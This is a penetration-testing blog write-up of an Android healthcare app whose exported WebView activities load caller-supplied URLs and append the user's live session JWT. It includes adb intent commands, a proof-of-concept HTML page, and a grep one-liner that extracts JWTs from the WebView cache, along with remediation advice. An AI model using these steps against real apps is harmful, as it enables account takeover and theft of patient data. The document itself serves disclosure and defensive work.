---
title: "Exported WebView Activities That Hand Your Session Token to Any URL"
date: 2027-01-02 09:00:00 +0700
excerpt: "Three exported activities in a healthcare Android app loaded a caller-supplied URL into a JavaScript-enabled WebView, and one of them appended the user's live session token to it first."
categories:
  - pentesting
tags:
  - android
  - mobile
  - webview
  - deep-link
toc: true
toc_label: "On this page"
---

{% raw %}
## TL;DR

During a mobile assessment of a healthcare Android app (called **redacted** here, package `com.redacted.app`), I found three `exported="true"` activities that take a URL from the incoming `Intent` and load it into a WebView with JavaScript enabled. There is no scheme or host allowlist.

- One activity can be reached through a normal deep link, and a boolean extra makes it load **any URL** the caller sends. No root needed.
- Another activity appends the user's **live session token and user ID** to the caller's URL before loading it. Whoever controls the URL receives a bearer token for the patient's account.
- The same WebView also has file access enabled, so `file://` URLs inside the app sandbox render too.
- Because the token travels in the URL, it is also written in plaintext to the WebView HTTP cache, and it was still there after the app had gone back to a guest session.

Activity and extra names below are renamed; the logic is unchanged.

## 1. Understanding the App

The app lets patients book appointments and check-ups, view lab results, and order home services. Several of these features are thin native screens wrapped around a WebView that loads a web page from the company's site.

I pulled the APK from Google Play and decompiled it with `jadx` and `apktool`. Dynamic testing ran on a rooted Android 13 test device with my own test account.

### A quick note on exported activities and WebViews

An activity marked `android:exported="true"` can be started by **any other app** on the device. If it reads data from the `Intent` (extras or the data URI) and trusts it, that data is attacker-controlled.

WebViews are a common place where this goes wrong. If an exported activity does `webView.loadUrl(intent.getStringExtra("url"))`, any app can make the victim app open an arbitrary page inside its own trusted UI, with JavaScript on. That gets worse if the app adds credentials to the URL first.

## 2. Finding the Sinks

Searching the decompiled code for `loadUrl(` and cross-checking against the manifest gave three exported activities that load a URL from an extra:

| Activity (renamed) | Extra | What it does with it |
|---|---|---|
| `HomeServiceActivity` | `url` | Appends token + user ID, then `loadUrl` |
| `CheckupActivity` | `URL` | Appends token + user ID, or loads raw when `is_detail=true` |
| `AiBookingActivity` | `webview_url` | Appends token + user ID, then `loadUrl` |

All three have an empty `android:permission=""`, and none calls `getCallingPackage()` or checks the caller in any other way.

The token-appending helper is the same in all three:

```java
// HomeServiceActivity.java
String url = write(
    getIntent().getStringExtra("url"),
    prefs.get("token"),
    prefs.get("user_id"),
    lang);
webView.loadUrl(url);

String write(String base, String token, String userId, String lang) {
    return base + "token=" + token + "&userId=" + userId + "&os=android&l=" + lang;
}
```

The WebView settings make things worse:

```java
settings.setJavaScriptEnabled(true);
settings.setJavaScriptCanOpenWindowsAutomatically(true);
settings.setDomStorageEnabled(true);
if (Build.VERSION.SDK_INT >= 30) settings.setAllowFileAccess(true);
```

`shouldOverrideUrlLoading` only special-cases `tel:`, `whatsapp:` and `http:`; anything else is loaded in the WebView.

## 3. PoC A: Arbitrary URL via Deep Link (No Root)

`CheckupActivity` handles the deep link `redacted://checkup`. Its logic looks roughly like this:

```java
String url = getIntent().getStringExtra("URL");

if (!intent.getBooleanExtra("is_detail", false)) {
    if (openedFromDeepLink) { handleDeepLink(); return; }
    webView.loadUrl(write(url, token, userId, lang));
    return;
}
// is_detail == true: load the caller's URL as-is
webView.loadUrl(url);
```

So a deep link that matches the intent filter, plus `is_detail=true` and a `URL` extra, goes straight to `loadUrl` with no checks:

```bash
adb shell am start -a android.intent.action.VIEW \
  -c android.intent.category.BROWSABLE \
  -d 'redacted://checkup' \
  --es URL 'http://192.168.18.35:8899/mcu?' \
  --ez is_detail true
```

The WebView tried to load my URL:

<figure><img src="/assets/images/posts/exported-webview-token-leak/01.png" alt="WebView trying to load the attacker URL, blocked only by cleartext policy" loading="lazy"><figcaption>The caller's URL reaches the WebView. It only fails because my test listener used plain HTTP.</figcaption></figure>

`ERR_CLEARTEXT_NOT_PERMITTED` comes from the network security policy, not from URL validation. The URL was accepted and passed to the WebView; a real attacker would just use an `https://` page. I also reproduced this from a small helper app with **no permissions**, so it does not need root or adb.

## 4. PoC B: Live Session Token Sent to the Caller's URL

`HomeServiceActivity` appends the token whenever the intent has no data URI. To see exactly what the WebView loads without sending a real token over the network, I pointed it at a local HTML file that prints its own URL:

```html
<h2>token sink PoC</h2>
<div id=x>pending</div>
<script>document.getElementById("x").innerText = location.href</script>
```

```bash
adb shell 'su -c "am start -n com.redacted.app/.HomeServiceActivity \
  --es url file:///data/data/com.redacted.app/files/poc.html?"'
```

The page showed:

```
file:///data/data/com.redacted.app/files/poc.html?token=<REDACTED_JWT>&userId=<REDACTED>&os=android&l=en
```

<figure><img src="/assets/images/posts/exported-webview-token-leak/02.png" alt="PoC page printing its URL, which now contains the session token" loading="lazy"><figcaption>The activity appended the live JWT to the URL I passed in (token redacted).</figcaption></figure>

The token is the real session JWT of the logged-in account (HS256, valid for about three more months at the time of testing), and it authenticates the app's API. With an `https://attacker` URL instead of a local file, the token and user ID land in the attacker's server logs.

A note on reproducibility: on my test ROM, an explicit intent without a data URI from a normal app was blocked by an OEM backport of Android 16's "Safer Intents" check, so I triggered this path as root. On stock Android 15 and older, and on Android 16 when the app has not opted in through `intentMatchingFlags` (this app has not), explicit intents to exported activities do not need to match an intent filter, so a normal app can do the same. The OS check is a device-level mitigation, not a fix in the app.

## 5. Bonus: `file://` Loads in the App Sandbox

Because `setAllowFileAccess(true)` is set on API 30+, the same WebView renders files from the app's private directory:

<figure><img src="/assets/images/posts/exported-webview-token-leak/03.png" alt="file:// page rendered inside the app's WebView with token and user ID appended" loading="lazy"><figcaption><code>file://</code> page from the app sandbox rendered in the WebView.</figcaption></figure>

This is a hardening issue more than an exploit on its own: an attacker app cannot write files into the victim's sandbox (my PoC file was placed as root), and the settings needed to read other local files from a `file://` page (`setAllowFileAccessFromFileURLs` / `setAllowUniversalAccessFromFileURLs`) are not enabled.

For comparison, `CheckupActivity` does not enable file access, and the same URL is refused:

<figure><img src="/assets/images/posts/exported-webview-token-leak/04.png" alt="Control: another activity refuses the same file:// URL with ERR_ACCESS_DENIED" loading="lazy"><figcaption>Control test: <code>ERR_ACCESS_DENIED</code> where file access is off.</figcaption></figure>

## 6. The Token Also Lands in the WebView HTTP Cache

Putting the token in the URL has a side effect: Chromium's disk cache stores the full request URL in plaintext. On the rooted test device, the app's data directory showed the usual layout, with the WebView cache under `cache/WebView/`. Note that the app in the screenshot is on the home screen as **"Hi Guest"**, with no logged-in account.

<figure><img src="/assets/images/posts/exported-webview-token-leak/05.png" alt="Root shell in the app data directory; the app itself shows a guest session" loading="lazy"><figcaption>Root shell in the app's data directory, while the app shows a guest session (package name and app UI redacted).</figcaption></figure>

Searching the cache files for JWTs still returned two tokens:

```bash
cd "/data/data/com.redacted.app/cache/WebView/Default/HTTP Cache/Cache_Data"
strings * | grep -oE 'eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+' | sort -u
```

Decoding the payloads gave the same user twice, with the user ID, phone number and patient ID inside, and no `jti`:

```json
{"user":{"userID":<redacted>,"phoneNumber":"<redacted>","patientId":"<redacted>"},"iat":1796961378,"exp":1805601378}
{"user":{"userID":<redacted>,"phoneNumber":"<redacted>","patientId":"<redacted>"},"iat":1796307084,"exp":1804947084}
```

<figure><img src="/assets/images/posts/exported-webview-token-leak/06.png" alt="Two JWTs extracted from the WebView cache and their decoded payloads" loading="lazy"><figcaption>Two real session JWTs recovered from the WebView cache, with decoded payloads (tokens and PII redacted).</figcaption></figure>

The two tokens were issued on 3 and 11 December and valid for 100 days each, until March 2027. In a separate read-only check earlier the same day, I called an API endpoint with each token: both returned `200 OK`, including the older one that had already been replaced by a newer token. I did not take a screenshot of that request.

In the code, the logout and 401 handlers only clear the app's encrypted preferences. They never call `WebView.clearCache`, `CookieManager.removeAllCookies` or `WebStorage.deleteAllData`, and there is no server-side revoke call.

To be precise about what this shows: reading the cache needs root or forensic access to the device, so this is not a remote attack. And I did not run the full "press Sign Out, then replay the token" test. What the evidence does show is that a live, long-lived token and patient identifiers sit in plaintext on disk after the app session is gone, and that older tokens stay valid on the server.

## 7. Security Impact

- **Account takeover.** Any app on the device can make the victim app send its bearer token and user ID to an attacker's server. The token gives access to the patient's appointments, lab results and prescriptions.
- **Phishing inside a trusted app.** An attacker page runs with JavaScript inside the real app's screen and toolbar, which makes a fake login or payment form convincing.
- **Token left on disk.** Anyone with root or forensic access to the device can pull a session token that stays valid for up to 100 days, along with the patient's phone number and patient ID.

## 8. Remediation

1. Set `exported="false"` on activities that are only opened internally, or protect them with a signature-level permission.
2. Never put the session token in a URL. Send it in a header or use a short-lived one-time ticket.
3. Allowlist scheme and exact host before `loadUrl`, and do not let a caller-controlled flag like `is_detail` skip that check.
4. Turn off `setAllowFileAccess` and the other file access settings in the WebView.
5. On logout, clear the WebView cache, cookies and web storage, and revoke the token on the server.

## Conclusion

Each piece alone looks minor: an exported activity, a URL extra, a helper that adds the token to a link. Together they let any app on the device receive a patient's session token.

When testing Android apps, list every exported activity that calls `loadUrl`, and check what is added to the URL before it loads.

Thanks for reading.
{% endraw %}
